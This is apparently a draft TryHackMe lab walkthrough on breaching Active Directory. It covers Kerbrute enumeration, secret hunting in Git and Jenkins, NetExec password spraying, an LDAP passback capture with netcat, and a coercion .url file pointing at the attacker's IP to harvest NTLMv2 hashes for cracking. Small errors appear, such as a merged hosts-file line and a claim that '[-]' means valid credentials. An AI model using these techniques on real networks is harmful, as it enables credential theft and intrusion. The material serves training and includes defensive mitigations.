In an Active Directory (AD) environment, everything starts with that first set of valid credentials. Without them, you can't enumerate, you can't move laterally, and you certainly can't escalate privileges. The process of obtaining those initial credentials is what we call breaching.

In this room, we will explore several common techniques attackers use to gain that initial foothold. Starting with nothing more than network access, we will work through a natural attack progression, from reconnaissance and credential hunting through to password spraying and authentication coercion, to obtain valid AD credentials.

## Learning Objectives

In this room, you will learn:

- The principle and methodology for breaching AD environments
- Enumerating valid usernames with Kerbrute and performing password spraying attacks
- An introduction in to the world of authentication coercion and coercion-based breaches
- Common mitigations to protect against these breaching techniques


If you are going to use your own attack machine, an OpenVPN configuration file will have been generated for you once you join the room. Click the **Download VPN Profile** button in the Network Control Panel:

![](https://cdn-images.tryhackme.com/user-uploads/6093e17fa004d20049b6933e/room-content/6093e17fa004d20049b6933e-1777815700610.png)

Use an OpenVPN client to connect. This example is shown on the [Linux](https://tryhackme.com/access#pills-linux) machine; use this guide to connect using [Windows](https://tryhackme.com/access#pills-windows) or [macOS](https://tryhackme.com/access#pills-macos).

OpenVPN

```bash
user@tryhackme:$ sudo openvpn ad-breach.ovpn
2026-05-01 15:30:18 OpenVPN 2.6.14 aarch64-apple-darwin24.2.0 [SSL (OpenSSL)] [LZO] [LZ4] [PKCS11] [MH/RECVDA] [AEAD]
2026-05-01 15:30:18 library versions: OpenSSL 3.6.1 27 Jan 2026, LZO 2.10
[....]
2026-05-01 15:30:20 /sbin/ifconfig utun4 192.168.21.2 192.168.21.2 netmask 255.255.255.0 mtu 1500 up
2026-05-01 15:30:20 /sbin/route add -net 192.168.21.0 192.168.21.2 255.255.255.0
add net 192.168.21.0: gateway 192.168.21.2
2026-05-01 15:30:20 /sbin/route add -net 192.168.11.0 192.168.21.1 255.255.255.0
add net 192.168.11.0: gateway 192.168.21.1
2026-05-01 15:30:20 Initialization Sequence Completed
```

The "Initialization Sequence Completed" message tells you you are now connected to the network.

## DNS Configuration

Before we begin, we need to ensure our attacker machine can resolve the hostnames used in this lab. The network diagram above shows the environment we'll be working with:

|Host|IP Address|Role|
|---|---|---|
|ROOTDC.THM.LOC|192.168.12.100|Domain Controller (AD DS, DNS, Kerberos)|
|SERVER1.THM.LOC|192.168.12.51|File Server (writable SMB share)|
|WRK.THM.LOC|192.168.12.61|Employee Workstation|
|WebServer|192.168.12.71|Internal services (Gitea, Jenkins, Printer)|

The WebServer hosts three services behind an Nginx reverse proxy, each accessible via its own hostname: `git.thm.loc`, `ci.thm.loc`, and `printer.thm.loc`.

There are two ways to configure name resolution on your attacker machine:

**Option 1: Use the DC as Your DNS Server (Other Hosts)**

When using your own attack machine, the domain controller serves as the DNS server for `thm.loc`, so pointing your resolver at it handles all domain lookups automatically:

```shell
user@attackbox:~$ sudo systemctl disable --now systemd-resolved
user@attackbox:~$ echo "nameserver 192.168.12.100" | sudo tee /etc/resolv.conf
```

This is the recommended approach, as it also enables DNS-based enumeration such as SRV record lookups in Task 3. If you need external internet resolution as well, add a second line: `nameserver 1.1.1.1`.

**Option 2: Static /etc/hosts Entries (AttackBox)**

On the AttackBox, and if you'd rather not change your DNS configuration, you can add the entries manually:

```shell
user@attackbox:~$ sudo nano /etc/hosts
```

Add the following:

```shell
192.168.12.100    thm.loc
192.168.12.71     git.thm.loc ci.thm.loc printer.thm.loc192.168.12.51     SERVER1.thm.loc
```

This works for all the practical exercises, but note that SRV record queries in Task 3 will still need to target the DC's IP directly, since `/etc/hosts` doesn't handle SRV records.

If you encounter any issues, please reach out to us on [Discord](https://discord.com/invite/tryhackme) or via email at `support@tryhackme.com`.


## Active Directory Breaches

## What is AD Breaching?

Before we start hunting for credentials, let's take a step back and understand what we actually mean by "breaching" Active Directory. In simple terms, AD breaching is the process of obtaining an initial set of valid AD credentials when starting from scratch. It is the very first phase of any AD attack chain. Without that first set of credentials, we can't enumerate the domain, move laterally, or escalate privileges.

![AD Breaching](https://cdn-images.tryhackme.com/user-uploads/6989b1062386d3517f652edd/room-content/6989b1062386d3517f652edd-1778578070677.png)

## Why Initial Credentials Matter

It might seem like a single set of low-privileged credentials wouldn't be worth much. After all, a standard domain user can't access sensitive servers or modify AD objects. However, even the most basic domain account opens the door to a significant amount of information. Once authenticated, we can query AD for users, groups, computers, group policies, and trust relationships, information that is typically hidden from unauthenticated users. In many cases, this initial enumeration reveals the misconfigurations and attack paths that lead all the way to Domain Admin. The hardest part is often just getting that first foothold.

## The AD Attack Surface

A typical AD environment exposes a range of services and protocols that can be targeted during the breaching phase. These include:

- **SMB (TCP 445):** File shares, printers, and remote administration. Often the first target for password spraying and credential testing.
- **LDAP (TCP 389/636):** The directory service protocol used to query and manage AD objects. Misconfigured devices often store LDAP credentials that can be recovered.
- **HTTP/HTTPS:** Web-based services such as internal portals, CI/CD platforms, and device management interfaces frequently expose credentials in logs, configuration pages, or code repositories.
- **Kerberos (TCP/UDP 88):** The domain's primary authentication protocol. Its pre-authentication mechanism can be abused to validate whether usernames exist in the domain.
- **DNS (TCP/UDP 53):** Used to resolve hostnames within the AD environment and can help us identify key infrastructure such as domain controllers and mail servers.

Each of these services represents a potential avenue for obtaining that first set of credentials, whether through credential discovery, password spraying, or coercion attacks.

## Starting Positions

In a real engagement, you will typically find yourself in one of two starting positions:

- **Unauthenticated (black-box):** You have network access but no valid domain credentials. This is the classic initial access scenario. You must enumerate, spray, or coerce your way to a valid account. This is the position we will simulate in this room.
- **Authenticated (grey-box):** You already have a valid set of low-privileged credentials, perhaps from an earlier engagement phase, a phishing campaign, or an OSINT discovery. From here, you can skip straight to enumeration and look for escalation paths.

Regardless of the starting position, the goal remains the same: obtain valid AD credentials that allow us to move deeper into the environment. In the following tasks, we will work through several common techniques to achieve exactly that.


OSINT and Target Reconnaissance

Before launching any active attacks against an AD environment, we first need to build an initial picture of the target. In a real engagement, this typically starts with open-source intelligence (OSINT) gathering, collecting information about the organisation and its employees from publicly available sources. The goal at this stage is simple: build a list of potential usernames that we can validate against the domain.

## Gathering Usernames From OSINT

In practice, there are several public sources where employee names and username formats can be discovered:

- **LinkedIn:** Employee profiles often reveal full names, job titles, and reporting structures. Tools such as [linkedin2username](https://github.com/initstring/linkedin2username) can automate the process of scraping employee names and generating username lists in common formats.
- **GitHub and GitLab**: Developers sometimes commit code using their corporate email addresses, revealing the organisation's email format and individual usernames.
- **Public data breaches:** Breach databases may contain email addresses from the target domain, which directly reveal the username format.
- **Corporate websites:** "About Us" and "Meet the Team" pages frequently list employee names that can be converted into potential usernames.
- **Job listings:** Recruitment posts can reveal internal technologies, team structures, and even naming conventions.

![](https://cdn-images.tryhackme.com/room-icons/68d2c1e7ab94268f6271de1d-1771765213861)

**Note:** In this room's lab environment, we won't be performing real OSINT. Instead, a wordlist of potential usernames has been provided for you. However, understanding where these lists come from in the real world is an important part of the methodology.

## Common Username Formats

Once you have a list of employee names, the next step is to generate potential usernames. Organisations typically follow a consistent naming convention for their AD accounts. The most common formats include:

|Format|Example (for Jane Smith)|
|---|---|
|`first.last`|`jane.smith`|
|`firstlast`|`janesmith`|
|`flast`|`jsmith`|
|`first.l`|`jane.s`|
|`first`|`jane`|
|`last.first`|`smith.jane`|

The key is to identify which format the target organisation uses. Often, even a single confirmed email address or username from OSINT is enough to determine the convention. From there, you can generate a full list of potential usernames from the employee names you have gathered.

## Username Enumeration with Kerbrute

As this is a lab, some OSINT has already been performed. Click the **Download Task Files** button in the top-right of this task to get the list of usernames found in the OSINT hunt.

With a list of potential usernames in hand, we can validate which ones actually exist in the target domain using [Kerbrute](https://github.com/ropnop/kerbrute). Kerbrute exploits a behaviour in Kerberos pre-authentication. When we send an Authentication Service Request (AS-REQ) for a username, the Key Distribution Centre (KDC) responds differently depending on whether the account exists:

- If the username **does not exist**, the KDC returns a `KDC_ERR_C_PRINCIPAL_UNKNOWN` error.
- If the username **does exist**, the KDC requests pre-authentication, confirming the account is valid.

This is particularly useful because username enumeration via Kerberos **does not trigger account lockouts,** failed pre-authentication requests are not counted as failed login attempts. However, it does generate Windows Event ID `4768` (Kerberos Authentication Service requests) on the domain controller, so it is not entirely silent.

## Enumerating Usernames

Place the username wordlist that has been provided in a file at `file.txt` on the AttackBox. Let's use Kerbrute to validate these potential usernames against the target domain:

```
kerbrute userenum -d thm.loc --dc 192.168.12.100 usernames-1777830419734.txt
```

Let's break down the parameters:

- `userenum`: The Kerbrute module for username enumeration.
- `-d thm.loc`: The target domain. Kerbrute uses this as the Kerberos realm.
- `--dc 192.168.12.100`: The IP address of the domain controller to send requests to. If omitted, Kerbrute will attempt to resolve a DC via DNS SRV records.
- `/root/usernames.txt`: The wordlist of potential usernames to test.

You should see output similar to the following:

![[Pasted image 20261127160809.png]]


Each line marked with `[+] VALID USERNAME` represents a confirmed domain account. These validated usernames now form our target list for subsequent tasks. We will use them for password spraying in Task 5 and they may also appear in credentials discovered in Task 4.

You can save Kerbrute's output to a file using the `-o` flag for easier processing later:

```
kerbrute userenum -d thm.loc --dc 192.168.12.100 usernames-1777830419734.txt -o valid_users.txt
```

## DNS Enumeration

Alongside username gathering, it is worth performing basic DNS enumeration to identify key services in the AD environment. DNS is the backbone of AD. Domain controllers, mail servers, and other critical infrastructure are all registered as DNS records. A few useful lookups include:

```shell
# Identify domain controllers via SRV records
user@attackbox:~$ nslookup -type=SRV _ldap._tcp.dc._msdcs.thm.loc 192.168.12.100

# Identify the Kerberos KDC
user@attackbox:~$ nslookup -type=SRV _kerberos._tcp.thm.loc 192.168.12.100

# Identify mail servers
user@attackbox:~$ nslookup -type=MX thm.loc 192.168.12.100
```

These queries help us map out the environment before we start launching active attacks. Knowing where the domain controllers, mail servers, and other services sit gives us a clearer picture of the network topology.

![[Pasted image 20261127160930.png]]

## Credential Discovery
## Credential Discovery in Exposed Services

One of the most effective ways to obtain initial credentials is to look for them in places where developers and administrators have inadvertently left them. In many organisations, internal services such as Git repositories, CI/CD platforms, and file shares are poorly secured and they frequently contain credentials in plain text. This is often the path of least resistance during the breaching phase, and maps to the [MITRE ATT&CK technique T1552 (Unsecured Credentials)](https://attack.mitre.org/techniques/T1552/).

## Why Exposed Services are a Goldmine

Developers and administrators regularly work with credentials as part of their daily workflows including database connection strings, service account passwords, API keys, and deployment secrets. Under pressure to deliver quickly, these credentials often end up stored in places they shouldn't be:

- Committed to source code repositories
- Printed in CI/CD build logs
- Written into configuration files on shared drives
- Documented on internal wikis

Even when teams try to clean up after themselves, traces often remain. A password removed from a configuration file in the latest commit, for example, still exists in the Git commit history.

## Hunting Credentials in Git Repositories

[Git](https://git-scm.com/) repositories are one of the most common places to find leaked credentials. Even if a secret has been removed from the current version of a file, Git's version history preserves every change. This means we can search through previous commits for sensitive data that was once present.

When you find an accessible Git repository, whether it's an internal GitLab instance, a Gitea server, or a misconfigured `.git` directory exposed via a web server, there are several places to look:

- **Commit history:** Developers often commit credentials "temporarily" and remove them in a later commit. The secret persists in the log.
- **Configuration files:** Files like `.env`, `web.config`, `appsettings.json`, `config.php`, and `database.yml` frequently contain database passwords and API keys.
- **Hardcoded secrets:** Credentials embedded directly in source code, often left behind from development and testing.
- **CI/CD pipeline definitions:** Files like `Jenkinsfile`, `.gitlab-ci.yml`, or `.github/workflows/*.yml` may reference credentials or reveal where secrets are stored.

To manually search through a repository's commit history, we can use `git log` with the `-p` flag to show the diff for each commit, and pipe it through `grep` to look for keywords:

```shell
user@attackbox:~$ git log -p | grep -i "password\|secret\|token\|key\|credential"
```

For a more thorough and automated approach, tools like [TruffleHog](https://github.com/trufflesecurity/trufflehog) can scan an entire repository's commit history for high-entropy strings and known credential patterns:

```shell
user@attackbox:~$ trufflehog git file:///path/to/repo
```

## Hunting Credentials in Jenkins

[Jenkins](https://www.jenkins.io/) is one of the most commonly encountered CI/CD platforms on internal networks, and it is frequently a treasure trove of credentials. Jenkins instances are often configured with weak or default credentials (such as `admin:admin`), and in some cases, authentication is not enforced at all, allowing anonymous access to the dashboard, build logs, and job configurations.

There are several places where credentials can leak within Jenkins:

- **Build console output:** Build logs often print environment variables, connection strings, or deployment commands that contain credentials in plain text. Even when Jenkins masks credentials with `****`, improper Groovy string interpolation or custom scripts can bypass this protection.
- **Job configurations:** The XML configuration for each job (`config.xml`) may contain hardcoded credentials, especially in older or legacy jobs.
- **Environment variables:** Jenkins exposes environment variables to build steps. If a job prints its environment (e.g., using `env` or `set`), stored secrets may be revealed.
- **Workspace files:** Build workspaces may contain source code, configuration files, or deployment artefacts that include credentials.

If you can access the Jenkins web interface, start by browsing the build history and reading through console output for recent builds. You can also access build logs directly via the Jenkins API:

```shell
user@attackbox:~$ curl http://ci.thm.loc/job/JOB_NAME/lastBuild/consoleText | grep -i "password\|secret\|token\|credential"
```

## Practical Exercise

In your lab environment, there are two exposed services to investigate:

1. **An exposed Git repository:** Browse the repository and its commit history to find any credentials that have been committed. Navigate to [http://git.thm.loc/megacorp-admin/webapp-deploy](http://git.thm.loc/megacorp-admin/webapp-deploy) and see if you can find some passwords!
2. ![[Pasted image 20261127165054.png]]

3. **A Jenkins instance:** Access the Jenkins dashboard and examine the build logs for any leaked credentials. Navigate to [http://ci.thm.loc/](http://ci.thm.loc/) (login with `admin:admin`) and see if you can get some more!

![](https://cdn-images.tryhackme.com/room-icons/68d2c1e7ab94268f6271de1d-1771765215788)

**Tip:** Don't stop at the first finding. Even if you discover a complete set of credentials (username and password), keep looking. You may find additional accounts, service account names, or password patterns that will be useful in later tasks. A partial finding, such as a username without a password, still has value. You can add it to your list for password spraying in Task 5.

## Other Sources Worth Checking

While Git repositories and CI/CD platforms are the focus of this task, there are many other places where credentials can be found in a corporate environment. These include:

- **Internal wikis and documentation portals:** Onboarding guides and runbooks often contain default passwords or service account credentials.
- **Configuration files on network shares:** Files such as `web.config`, `bootstrap.ini`, and `unattend.xml` on accessible SMB shares may contain credentials.
- **LDAP anonymous binds:** Some domain controllers allow unauthenticated LDAP queries, which can reveal user accounts and attributes.
- **SNMP community strings:** Default SNMP community strings on network devices can expose device configurations that contain credentials.

These additional sources will be explored in greater depth in later rooms. For now, focus on the Git repository and Jenkins instance in the lab.

## Username Enumeration and Password Spraying

By this point, we should have a validated list of usernames from Task 3 and potentially some partial intelligence from Task 4, perhaps a default onboarding password, a naming pattern, or even a complete credential pair. If we haven't yet obtained valid credentials, our next approach is to try commonly used passwords against every username we've confirmed. This technique is known as **password spraying**.

## Password Spraying vs Brute-Forcing

It is important to understand the difference between brute-forcing and password spraying, as the distinction has a direct impact on whether we get results or lock ourselves out:

- **Brute-forcing** targets a single account and attempts many passwords against it. This is effective against weak accounts but will almost certainly trigger account lockout policies in an AD environment.
- **Password spraying** takes the opposite approach: we try a single password against many accounts before moving on to the next password. By limiting the number of authentication attempts per account, we stay below the lockout threshold.

Password spraying works because, despite organisations enforcing complexity requirements, users tend to gravitate towards predictable patterns. Passwords like `SeasonYear!` (e.g., `Summer2025!`), the company name followed by a number (e.g., `MegaCorp01!`), or a default password assigned during onboarding are remarkably common across large user populations.

## Understanding Lockout Policies

Before spraying, it is critical to understand the target domain's account lockout policy. If the policy locks accounts after 5 failed attempts within a 30-minute window, spraying 3 passwords in quick succession is a recipe for disaster as you will lock out every account on your list.

A safe approach is:

- Spray **one password** at a time across the entire user list.
- Wait for the lockout observation window to reset before attempting the next password.
- If you already have one valid credential from an earlier task, you can query the domain's password policy before you spray. NetExec makes this straightforward:

Terminal

```powershell
user@attackbox:~$ nxc smb 192.168.12.100 -u 'validuser' -p 'validpassword' --pass-pol
SMB 10.10.x.x 445 YOURDC [*] Windows Server 2022 Build 20348 x64 (name:RDC1) (domain:thm.loc) (signing:True) (SMBv1:False)
SMB 10.10.x.x 445 YOURDC [+] thm.loc\validuser:validpassword
SMB 10.10.x.x 445 YOURDC [+] Dumping password info for domain: THM
SMB 10.10.x.x 445 YOURDC Minimum password length: 8
SMB 10.10.x.x 445 YOURDC Password history length: 12
SMB 10.10.x.x 445 YOURDC Account Lockout Threshold: 5
SMB 10.10.x.x 445 YOURDC Reset Account Lockout Counter: 30
SMB 10.10.x.x 445 YOURDC Locked Account Duration: 30
SMB 10.10.x.x 445 YOURDC Password Complexity: ENABLED
SMB 10.10.x.x 445 YOURDC Minimum Password Age: 1
SMB 10.10.x.x 445 YOURDC Maximum Password Age: 42
```

In this example, the lockout threshold is 5 attempts, and the counter resets after 30 minutes. This means we can safely spray up to 4 passwords per 30-minute window without triggering lockouts.

![](https://cdn-images.tryhackme.com/room-icons/68d2c1e7ab94268f6271de1d-1771765213861)

**Note:** If you don't yet have any credentials to query the policy, the safest approach is to assume a conservative lockout threshold and spray only one password at a time with a generous delay between rounds.

## Spraying with NetExec

[NetExec](https://github.com/Pennyw0rth/NetExec) (nxc) is a powerful network exploitation tool and the successor to the now-archived CrackMapExec. It supports authentication testing across multiple protocols, including SMB, LDAP, WinRM, RDP, and MSSQL, making it an ideal tool for password spraying.

Before we can spray, let's first do a bit of cleanup of the output from Kerbrute:

```shell
grep "VALID USERNAME" valid_users.txt | awk '{print $NF}' | sed 's/@thm.loc//' > clean_users.txt
```


![[Pasted image 20261127174240.png]]

Let's spray a single password against our validated username list over SMB. If you saved your valid usernames from Task 3 to a file, you can use it directly:

```shell
user@attackbox:~$ nxc smb 192.168.12.100 -u clean_users.txt -p 'MegaCorp01!' --continue-on-success
```

Let's break down the parameters:

- `smb`: The protocol to use for authentication. SMB (port 445) is the most common target for spraying against a domain controller.
- `192.168.12.100`: The IP address of the target domain controller.
- `-u valid_users.txt`: A file containing the usernames to spray (one per line).
- `-p 'MegaCorp01!'`: The single password to spray against all usernames.
- `--continue-on-success`: By default, NetExec stops after the first successful login. This flag tells it to continue testing all usernames, which is essential during a spray to identify all accounts using the same password.

## Interpreting the Results

The output tells us several things at a glance:

- `[+]`: A successful authentication. The username and password combination is valid. This is our target — a breached credential.
- `[-] STATUS_LOGON_FAILURE`: The password is incorrect for this account. This is the expected response for most accounts during a spray.
- `[-] STATUS_ACCOUNT_DISABLED`: The account exists but has been disabled. This doesn't count as a failed login attempt, so it won't contribute to lockouts, but we can't use it.
- `[-] STATUS_ACCOUNT_LOCKED_OUT`: The account has been locked out. If you see this, **stop spraying immediately** — you may be triggering lockouts. Review the lockout policy and adjust your approach.
- `(Pwn3d!)`: If this appears after a successful login, the account has local administrator privileges on the target host. This is an even bigger win than a standard domain user.

![](https://cdn-images.tryhackme.com/room-icons/68d2c1e7ab94268f6271de1d-1771765215788)

**Tip:** If you see `STATUS_ACCOUNT_LOCKED_OUT` for any account during your spray, stop and investigate. You can also use NetExec's `--jitter` flag to introduce random delays between authentication attempts, reducing the risk of lockouts and detection: `nxc smb 192.168.12.100 -u clean_users.txt -p 'MegaCorp01!' --continue-on-success --jitter 2-5`

## Other Spray Targets

In this task, we sprayed against SMB on the domain controller. However, password spraying can also target other AD-integrated services, including Outlook Web Access (OWA), RDP, VPN portals, and LDAP. These alternative spray targets will be explored in later rooms. NetExec supports many of these protocols natively. You can simply swap `SMB` for `RDP`, `LDAP`, `WinRM`, or `MSSQL` in the command syntax.


Coersion Attacks

Introduction to Authentication Coercion
So far, we have looked at techniques that involve either discovering existing credentials or guessing them. In this task, we'll explore a different approach entirely called coercion attacks. Instead of searching for credentials or spraying passwords, coercion tricks a device or user into sending authentication material to an attacker-controlled listener. This maps to MITRE ATT&CK technique T1187 (Forced Authentication).

We will cover two beginner-friendly coercion techniques: an LDAP passback attack against a misconfigured network printer, and file-based coercion on a writable file share.

What Is an LDAP Passback Attack?
Many network devices such as printers, scanners, and multifunction peripherals (MFPs) integrate with Active Directory via LDAP to support features like scan-to-email, address book lookups, and user authentication at the device panel. To make this work, the device stores a set of LDAP credentials (typically a service account) that it uses to bind to the domain controller and perform directory queries.

An LDAP passback attack exploits this by redirecting the device's LDAP connection to an attacker-controlled listener. The attack flow is straightforward:

Access the device's web-based administration interface (the Embedded Web Service), often using default or weak credentials.
Navigate to the LDAP configuration page.
Replace the legitimate LDAP server IP address with our attacker machine's IP address.
Trigger a connection test as most devices include a "Test Connection" or "Check Connection" button for exactly this purpose.
The device sends the stored LDAP credentials to our listener, and we capture them.
Why Does This Work?
MFPs and IoT devices are among the most overlooked assets during security hardening. Common issues include:

Default admin credentials: Devices are deployed with factory-default credentials and never changed. Common defaults include admin:admin (HP), admin: with a blank password (Ricoh), and ADMIN:canon (Canon).
Over-privileged service accounts: The LDAP service account is sometimes a Domain Admin, far exceeding what is required for directory lookups.
Plaintext LDAP (port 389): Many devices are configured to use unencrypted LDAP rather than LDAPS (port 636), meaning credentials are transmitted in clear text.
No credential rotation: Service account passwords for device integrations are rarely rotated, meaning a captured credential may remain valid for months or years.
Performing the Attack
In the lab, a network printer is accessible with its web admin panel exposed. Let's walk through the attack. Navigate to the printer application on http://printer.thm.loc/. 


First, access the printer's admin panel (using admin:admin) in your browser and locate the LDAP configuration page. You should see the current LDAP server IP and port, along with the service account username. The password field will be masked, but the device still stores the password internally.

Change the LDAP server IP address to your tun0 IP and a different port (such as 3489) and press Save Settings to save these settings before you continue. 

![[Pasted image 20261127182524.png]]

Before triggering the test connection, we need to set up a listener to capture the credentials. For a device configured to use plaintext LDAP on port 389, a simple Netcat listener is often sufficient:

```
nc -lvnp 3489
```

**Note:** On the Attackbox port `389`, the default LDAP port, is already in use. Hence we are using `3489`

Now, return to the printer's admin panel and click the **Test Connection** button. The device will attempt to authenticate to our listener using the stored LDAP credentials. Back in our Netcat terminal, we should see the incoming connection with the credentials in the output:

![[Pasted image 20261127182728.png]]


The output will contain the service account's distinguished name (DN) and the plaintext password. The exact format depends on the device so you may need to look through the raw data for the credential string.

![](https://cdn-images.tryhackme.com/room-icons/68d2c1e7ab94268f6271de1d-1771765213861)

**Note:** Some modern devices negotiate SASL authentication or TLS-wrapped LDAP, in which case a simple Netcat listener won't capture plaintext credentials. In these situations, you would need to set up a rogue LDAP server (e.g., using `slapd` or Impacket's `ldapd.py`) that can handle the negotiation and capture the bind credentials. For this room, the target device uses plaintext LDAP, so Netcat is sufficient.

## Verifying the Captured Credentials

With the captured username and password, we can verify that the credentials are valid using NetExec:

```
nxc smb 192.168.12.100 -u 'svc.ldap' -p 'CAPTURED_PASSWORD'
```


![[Pasted image 20261127182907.png]]

A `[-]` confirms valid domain credentials, but sadly this account is disabled. No matter, there are other ways we look to breach the perimeter!

## What is File-Based Coercion?

File-based coercion takes a different approach to forcing authentication. Instead of reconfiguring a device, we place a specially crafted file on a writable network share. When a user browses that share using Windows Explorer, the operating system automatically attempts to render the file's icon. If the icon path points to a UNC path on our attacker machine (e.g., `\\TUN0_IP\share\icon.ico`), Windows will follow that path and send the browsing user's NTLMv2 hash to our listener, all without the user opening or clicking the file.

This works because Windows Explorer renders icons and thumbnails for files in a directory as soon as it is opened. Certain file types, including `.url` (Internet Shortcut) files, allow an `IconFile` field that specifies where the icon should be loaded from. If this field contains a UNC path to an external host, Windows will silently initiate an SMB authentication attempt to that host, leaking the user's NTLMv2 hash.

![Coercion Attack](https://cdn-images.tryhackme.com/user-uploads/6989b1062386d3517f652edd/room-content/6989b1062386d3517f652edd-1778578953501.png)

![](https://cdn-images.tryhackme.com/room-icons/68d2c1e7ab94268f6271de1d-1771765213861)

**Note:** Historically, `.scf` (Shell Command File) and `desktop.ini` files were used for the same attack. However, Microsoft has patched these vectors on fully updated Windows 10 and 11 systems. `.url` files remain effective on current Windows versions and are the recommended technique for this attack.

## Creating a Malicious .url File

The syntax for a `.url` file is minimal, including just a few lines in an INI-style format:

```shell
user@attackbox:~$ cat > @Shortcut.url << 'EOF'
[InternetShortcut]
URL=http://thm.loc
WorkingDirectory=thm
IconFile=\\YOURTUN0IP\icons\icon.ico
IconIndex=1
EOF
```

![](https://cdn-images.tryhackme.com/room-icons/68d2c1e7ab94268f6271de1d-1771765213861)

**Important**: The `'EOF'` (with quotes) is deliberate. Without the quotes, bash will interpret the double backslashes in the IconFile path as single backslashes, resulting in an invalid UNC path that won't trigger authentication.

Let's break this down:

- `[InternetShortcut]`: The file type header.
- `URL`: A URL for the shortcut to point to (this can be anything — it is not the coercion mechanism).
- `WorkingDirectory`: A working directory for the shortcut.
- `IconFile`: This is the critical field. The UNC path here will cause Windows to attempt SMB authentication to our attacker machine when it tries to load the icon.
- `IconIndex`: The icon index within the file (standard value).

Note the filename: **`@Shortcut.url`**. The leading `@` character ensures the file sorts to the top of the directory listing in Windows Explorer, which means it is one of the first files rendered, maximising the chance that the icon is loaded as soon as a user opens the share.

## Setting up Responder

Before placing the file on the share, we need a listener to capture the NTLMv2 hashes. [Responder](https://github.com/lgandx/Responder) is the go-to tool for this, it listens on multiple protocols and captures authentication material:

Terminal

```shell
user@attackbox:~$ sudo responder -I tun0

                                         __
  .----.-----.-----.-----.-----.-----.--|  |.-----.----.
  |   _|  -__|__ --|  _  |  _  |     |  _  ||  -__|   _|
  |__| |_____|_____|   __|_____|__|__|_____||_____|__|
                   |__|

           NBT-NS, LLMNR & MDNS Responder 3.x.x.x

[+] Listening for events...
```

Responder will listen on port 445 (SMB), among others, and capture any NTLMv2 hashes that are sent to our machine.

## Placing the File and Capturing the Hash

Now, upload the malicious `.url` file to the writable share. You can use `smbclient` to connect to the share and upload the file:

```shell
user@attackbox:~$ smbclient //SERVER1.thm.loc/shared-docs -U 'THM\alice.moore%MegaCorp01!'
smb: \> put @Shortcut.url
putting file @Shortcut.url as \@Shortcut.url (X.X kb/s) (average X.X kb/s)
smb: \> exit
```

Now we wait. When a user browses the share (in this lab, a simulated user will browse the share periodically), Windows Explorer will attempt to load the icon from our UNC path. Back in our Responder terminal, we should see the captured NTLMv2 hash:

```shell
[SMB] NTLMv2-SSP Client   : 192.168.x.x
[SMB] NTLMv2-SSP Username : THM\sarah.jones
[SMB] NTLMv2-SSP Hash     : sarah.jones::THM:1122334455667788:A1B2C3D4E5F6...[SNIP]
```

We have captured an NTLMv2 hash. However, unlike the LDAP passback attack where we obtained a plaintext password, this is a **Net-NTLMv2 hash,** which cannot be used directly for pass-the-hash attacks. We need to crack it offline.
```
hashcat -m 5600 NThash.txt /usr/share/wordlists/rockyou.txt \
-O -w 1 --force
```

Once cracked, we have another valid set of AD credentials, obtained without ever spraying a password or discovering an exposed secret.

---

## A Note on Advanced Coercion Techniques

The two techniques covered in this task are just the tip of the iceberg when it comes to authentication coercion. More advanced techniques, including PetitPotam, PrinterBug/SpoolSample, and DFSCoerce, can force domain controllers and other high-value machines to authenticate to an attacker-controlled listener. Combined with relay attacks (where you forward the captured authentication rather than cracking it), these techniques form some of the most potent AD attack chains available today. These will be explored in depth in dedicated rooms later in the module.

### Mitigations


Now that we've explored several techniques for breaching an AD environment, let's shift perspective and look at how organisations can defend against them. Understanding mitigations doesn't just make you a better defender, it makes you a better attacker. Knowing what controls to expect helps you identify when they're absent and adjust your approach accordingly.

Below is a summary of defensive measures mapped to each breaching technique covered in this room.

## Secrets Management

Credentials in Git repositories, CI/CD build logs, and configuration files were among the easiest wins in our engagement. Mitigating this requires a disciplined approach to secrets management:

- Use a dedicated secrets vault (such as HashiCorp Vault, Azure Key Vault, or AWS Secrets Manager) to store and retrieve credentials rather than embedding them in source code or configuration files.
- Implement pre-commit hooks using tools like TruffleHog or Gitleaks to scan for secrets before they are committed to version control.
- Regularly audit existing repositories for historical credential exposure. Remember, a secret removed in the latest commit still exists in Git history.
- Rotate credentials immediately when exposure is detected. Removing the secret from the code is not enough; the old credential must be invalidated.
- Mask or redact secrets in CI/CD build logs and restrict access to build output to authorised personnel only.

## Password Policies and Account Lockout

Password spraying was effective because users chose predictable passwords that met complexity requirements on paper but were easily guessable in practice. Strong password policies should include:

- A minimum password length of 14 or more characters. Length is far more effective than complexity alone.
- Banning common passwords and organisation-specific patterns (e.g., company name + year, season + year) using custom banned password lists. Azure AD Password Protection and similar tools can enforce this.
- Avoiding organisation-wide default passwords for new accounts. Each new account should receive a unique, randomly generated initial password.
- Configuring account lockout thresholds carefully. A threshold that is too low (e.g., 3 attempts) causes operational disruption; too high (e.g., 50 attempts) gives attackers room to spray freely. A threshold of 5–10 attempts with a 30-minute observation window is a common balance.
- Monitoring for distributed authentication failures across multiple accounts. This is the signature of a password spray and should trigger an alert even if no single account hits the lockout threshold.

## Device Hardening

The LDAP passback attack relied entirely on a printer with default credentials and a plaintext LDAP configuration. Hardening network devices involves:

- Changing default administrative credentials on all network devices including printers, scanners, MFPs, and IoT devices before deployment.
- Using LDAPS (port 636) instead of plaintext LDAP (port 389) for all directory integrations. When LDAP traffic is encrypted, a passback attack captures an encrypted session rather than plaintext credentials.
- Restricting access to device admin interfaces by IP address or VLAN. These interfaces should not be accessible from general user networks.
- Using dedicated, low-privilege service accounts for device LDAP integrations, never a Domain Admin or other highly privileged account. The service account should have read-only access limited to the specific directory objects the device needs (e.g., address book lookups).
- Including network devices in regular vulnerability scanning and asset management programmes.

## File Share Security

File-based coercion was possible because a share had overly permissive write access. Securing file shares requires:

- Enforcing the principle of least privilege on share permissions. Users should only have write access to shares where they genuinely need it.
- Monitoring shares for suspicious file types such as `.url`, `.lnk`, `.scf`, and `desktop.ini` files should rarely appear on data shares and can be flagged by file integrity monitoring or endpoint detection rules.
- Auditing share access to detect anomalous patterns, such as a new file appearing followed by a burst of SMB authentication attempts to an external IP.

## NTLM Hardening

The file-based coercion attack captured an NTLMv2 hash because the victim's machine automatically attempted NTLM authentication to our attacker-controlled listener. Hardening NTLM involves:

- Disabling NTLMv1 entirely and enforcing NTLMv2 as the minimum authentication level via Group Policy (`Network Security: LAN Manager authentication level` set to "Send NTLMv2 response only. Refuse LM & NTLM").
- Enforcing SMB signing on all domain machines to prevent relay attacks that intercept and forward NTLM authentication.
- Blocking outbound SMB traffic (TCP 445) at the network perimeter firewall. There is rarely a legitimate reason for internal workstations to initiate SMB connections to external IP addresses.
